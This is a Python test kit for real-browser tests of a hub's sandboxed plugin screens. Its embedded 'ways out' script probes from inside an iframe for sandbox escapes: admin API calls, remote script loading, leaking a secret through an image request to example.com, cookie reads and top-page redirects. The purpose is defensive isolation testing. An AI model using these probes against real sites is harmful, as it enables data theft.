"""What a plugin's real-browser test is written with.

A screen's page is tested where the screen lives, in a real browser, against a real hub. The test is a story:
a function that is handed a hub somebody has just claimed, with its superuser signed in on a phone-sized page,
and checks what a person would see and do.

    from kit import browser_test, OWNER_PIN

    async def story(t):
        await t.give("my-screen", ["sim-console"])
        frame = await t.screen("my-screen")
        t.check("it opens", frame is not None)

    browser_test(story)

Run it with the script beside this file, which starts the hub and stops it:

    <the platform>/testkit/browser/run.sh chromium my_screen_browser_test.py "" --plugin=<my screen's folder>

The launcher can start a pretend model, a pretend store and a pretend lamp beside the hub (--with-model,
--with-store, --with-lamp). A story finds them as t.model, t.store and t.lamp_port.

Needs Python and Playwright. Set CHROME_PATH to use a Chrome that is already installed. The test exits 0 when
every check passed.
"""
import asyncio, json, os, sys
from playwright.async_api import async_playwright

# The PIN the hub's first superuser is given in a test.
OWNER_PIN = "482915"
# A phone, one device pixel to a CSS pixel. A sandboxed screen is drawn by a separate process, and Chromium
# does not always carry a pretended pixel density into it: after a screenshot, a click meant for a screen
# could land at half its coordinates. With nothing to carry, there is nothing to get out of step.
PHONE = dict(viewport={"width": 390, "height": 844}, has_touch=True, is_mobile=True, device_scale_factor=1)
# Run in every page and frame before its own scripts: what kinds of message it has been sent, so that a test
# can wait for a screen to be told who it is for before asking anything of it. Nothing of the page is changed.
# Run inside a screen's frame: try every way out of it, and say what happened to each.
WAYS_OUT = """
async () => {
  const out = {};
  const attempt = async (name, fn) => { try { await fn(); out[name] = "ALLOWED"; } catch (e) { out[name] = "blocked"; } };
  const socket = (url) => new Promise((ok, no) => { const w = new WebSocket(url); w.onopen = () => { w.close(); ok(); }; w.onerror = () => no(new Error("refused")); });
  const base = document.baseURI.split("/screens/")[0];
  await attempt("read the hub's log over HTTP", () => fetch(base + "/api/log"));
  await attempt("ask the hub who is signed in", () => fetch(base + "/auth/me"));
  await attempt("use the superuser's tools", () => fetch(base + "/admin/api/all"));
  await attempt("open its own connection to the hub", () => socket(base.replace("http", "ws") + "/ws?screen=one-fader"));
  await attempt("reach the internet", () => fetch("https://example.com", { mode: "no-cors" }));
  await attempt("load a script from the internet", () => new Promise((ok, no) => { const s = document.createElement("script"); s.src = "https://example.com/x.js"; s.onload = ok; s.onerror = () => no(new Error()); document.head.append(s); }));
  await attempt("send data out through an image", () => new Promise((ok, no) => { const i = new Image(); i.onload = ok; i.onerror = () => no(new Error()); i.src = "https://example.com/leak.png?secret=1"; }));
  await attempt("read the page around it", () => parent.document.title);
  await attempt("read the hub page's storage", () => localStorage.getItem("x"));
  await attempt("read the session cookie", () => { if (!document.cookie) throw new Error("nothing"); });
  await attempt("open a popup", () => { const w = window.open("https://example.com"); if (!w) throw new Error(); w.close(); });
  await attempt("send the whole page somewhere else", () => { top.location.href = "https://example.com"; });
  out.origin = self.origin;
  return out;
}
"""

# Sent from inside a screen's frame: a set, and the hub's answer to it.
SET = """([plugin, key, value]) => new Promise((res) => {
  const ref = "kit-" + Math.random();
  addEventListener("message", (e) => { if (e.data.type === "ack" && e.data.ref === ref) res(e.data); });
  parent.postMessage({ type: "set", plugin, key, value, ref }, "*");
  setTimeout(() => res({ timeout: true }), 1500);
})"""
HEARD = "window.__kitHeard = []; addEventListener('message', (e) => { if (e.data && typeof e.data.type === 'string') window.__kitHeard.push(e.data.type); });"


class Test:
    """One run: the hub, the superuser's page, and what was checked."""

    def __init__(self, base, shots, browser, owner_ctx, owner, errors):
        self.base, self.shots, self.browser = base, shots, browser
        self.owner_ctx, self.owner, self.errors = owner_ctx, owner, errors
        self.results = []
        # Where the hub keeps its data, for a story that puts a file there as a person with the folder might.
        self.data = os.environ.get("HUB_DATA")
        # What the launcher started beside the hub, when it was asked to (--with-model, --with-store,
        # --with-lamp): the address of each, to give to the hub or to ask what it was sent.
        self.model = f"http://127.0.0.1:{os.environ.get('MODEL_PORT', '7009')}"
        self.store = f"http://127.0.0.1:{os.environ.get('STORE_PORT', '7008')}"
        self.lamp_port = os.environ.get("LAMP_PORT", "7007")

    def check(self, name, ok, detail=""):
        """Say whether one thing held. The test goes on either way, and fails at its end if any did not."""
        self.results.append(bool(ok))
        print(("PASS  " if ok else "FAIL  ") + name + (f"\n      {detail}" if detail and not ok else ""))
        return ok

    async def admin(self, path, body):
        """Ask the hub for something as its superuser, the way its own settings pages do."""
        r = await self.owner_ctx.request.post(self.base + path, data=json.dumps(body), headers={"content-type": "application/json"})
        return await r.json()

    async def state(self, plugin):
        """Every value a device holds now, as the hub has it."""
        return await (await self.owner_ctx.request.get(f"{self.base}/api/state?plugin={plugin}")).json()

    async def give(self, screen, drivers):
        """Give a screen the devices it may use. Until someone does, a screen reaches nothing."""
        return await self.admin("/admin/api/screen/connections", {"id": screen, "drivers": drivers, "confirm": OWNER_PIN})

    async def screen(self, screen, page=None, wait_ms=8000):
        """Open a screen the way a person does, and return its frame once the hub has put the page in it."""
        page = page or self.owner
        await page.goto(f"{self.base}/s/{screen}")
        waited = 0
        while waited < wait_ms:
            frame = next((f for f in page.frames if f"/screens/{screen}/" in f.url), None)
            # The hub's page connects for a screen once the screen says it is ready, and anything the screen
            # asks before then goes nowhere. The first thing the hub tells it is who it is for.
            if frame and await frame.evaluate("() => (window.__kitHeard || []).includes('hello')"):
                return frame
            await page.wait_for_timeout(100)
            waited += 100
        return None

    def beside(self, address):
        """Read something from what the launcher started beside the hub, such as what the pretend model was
        sent (`t.beside(t.model + "/heard")`). Never through a proxy: it is on this computer."""
        import urllib.request
        with urllib.request.build_opener(urllib.request.ProxyHandler({})).open(address) as r:
            return json.loads(r.read() or b"null")

    async def role(self, name, grants, home=None):
        """Make a role: what it may do on each screen, by the ids of the screen's abilities. Returns its id."""
        made = await self.admin("/admin/api/role", {"role": {"name": name, "grants": grants, **({"home": home} if home else {})}, "confirm": OWNER_PIN})
        if not made.get("ok"):
            raise RuntimeError(f"the role {name} could not be made: {made}")
        return made["role"]["id"]

    async def person(self, name, pin="739264", roles=(), slots=None):
        """Add someone, and have them join on a phone of their own with the invitation a superuser would hand
        them. Returns their page, signed in, and their id."""
        added = await self.admin("/admin/api/person", {"name": name})
        if not added.get("ok"):
            raise RuntimeError(f"{name} could not be added: {added}")
        who = added["person"]["id"]
        if roles:
            await self.admin("/admin/api/person/roles", {"id": who, "roles": list(roles), "confirm": OWNER_PIN})
        if slots:
            await self.admin("/admin/api/person/slots", {"id": who, "slots": slots})
        invited = await self.admin("/admin/api/person/invite", {"id": who})
        page = await self.page()
        await page.goto(f"{self.base}/join#{invited['code']}")
        await page.fill("#secret", pin)
        await page.fill("#again", pin)
        await page.click("#go")
        await page.wait_for_url(lambda u: "/join" not in u)
        return page, who

    async def add_from_store(self, store_id, name, settings=None, mode="act", holds=None):
        """Add a device from the store the launcher started (--with-store), give it its settings, and let it
        act. Waits until the device holds `holds`, a value's key, when one is named. Returns the device's id."""
        got = await self.admin("/admin/api/store/fetch", {"id": store_id})
        added = await self.admin("/admin/api/module/add", {"upload": got.get("upload"), "name": name, "confirm": OWNER_PIN})
        if not added.get("ok"):
            raise RuntimeError(f"{store_id} could not be added from the store: {got} {added}")
        device = added["id"]
        if settings:
            # A device says what settings it has once it has started. Until then there is nothing to fill in.
            for _ in range(80):
                saved = await self.admin("/admin/api/driver/settings", {"id": device, "settings": settings})
                if saved.get("ok"):
                    break
                await self.owner.wait_for_timeout(250)
        if mode:
            await self.admin("/admin/api/driver/mode", {"id": device, "mode": mode, "confirm": OWNER_PIN})
        if holds:
            for _ in range(120):
                if holds in await self.state(device):
                    break
                await self.owner.wait_for_timeout(250)
        return device

    async def ways_out(self, frame):
        """Try, from inside a screen's frame, every way a page might reach past it: the hub over HTTP, a
        connection of its own, the internet, the page around it, storage, cookies, a popup, sending the whole
        page elsewhere. Returns each by name as "blocked" or "ALLOWED", and the frame's `origin`. A screen
        that is shut in has every one blocked and an origin of "null"."""
        return await frame.evaluate(WAYS_OUT)

    async def config_folder(self):
        """The folder on the hub's computer where its configuration is also kept as files, and where someone
        who can only write files proposes a change: a device under devices/, a screen's document under
        screens/<screen>/."""
        told = await (await self.owner_ctx.request.get(self.base + "/admin/api/config")).json()
        return told.get("where")

    async def send(self, frame, plugin, key, value):
        """Ask the hub to set a value from inside a screen's frame, as the screen's own page would. Returns the
        hub's answer, or {"timeout": True} when it gave none."""
        return await frame.evaluate(SET, [plugin, key, value])

    async def shot(self, name, page=None, full_page=True):
        """Keep a picture of the page, when whoever ran the test asked for pictures."""
        if self.shots:
            await (page or self.owner).screenshot(path=f"{self.shots}/{name}.png", full_page=full_page)

    async def page(self, **context):
        """Another browser, as someone else would have: its own sign-in, the size of a phone unless told."""
        ctx = await self.browser.new_context(**(context or PHONE))
        await ctx.add_init_script(HEARD)
        page = await ctx.new_page()
        page.on("pageerror", lambda e: self.errors.append(str(e)))
        return page


def browser_test(story):
    """Run a story against the hub named on the command line: its address, the code that claims it, and
    optionally a folder for pictures."""
    if len(sys.argv) < 3:
        print(__doc__)
        sys.exit(2)
    base, claim = sys.argv[1].rstrip("/"), sys.argv[2]
    shots = sys.argv[3] if len(sys.argv) > 3 and sys.argv[3] else None
    results = []

    async def main():
        async with async_playwright() as p:
            engine = os.environ.get("BROWSER", "chromium")
            opts = {"args": ["--no-sandbox"]} if engine == "chromium" else {}
            if engine == "chromium" and os.environ.get("CHROME_PATH"):
                opts["executable_path"] = os.environ["CHROME_PATH"]
            b = await getattr(p, engine).launch(**opts)
            print(f"browser: {engine} {b.version}")
            errors = []
            owner_ctx = await b.new_context(**PHONE)
            await owner_ctx.add_init_script(HEARD)
            owner = await owner_ctx.new_page()
            owner.on("pageerror", lambda e: errors.append(str(e)))
            # The hub is claimed the way its first owner claims it: on its own page, with the code it printed.
            await owner.goto(base + "/")
            await owner.fill("#code", claim)
            await owner.fill("#name", "Owner")
            await owner.fill("#secret", OWNER_PIN)
            await owner.fill("#again", OWNER_PIN)
            await owner.click("#go")
            await owner.wait_for_url("**/admin")
            t = Test(base, shots, b, owner_ctx, owner, errors)
            try:
                await story(t)
            finally:
                t.check("no page said something went wrong", not errors, "; ".join(errors))
                results.extend(t.results)
                await b.close()

    asyncio.run(main())
    print(f"\n{sum(results)} of {len(results)} checks passed")
    sys.exit(0 if results and all(results) else 1)
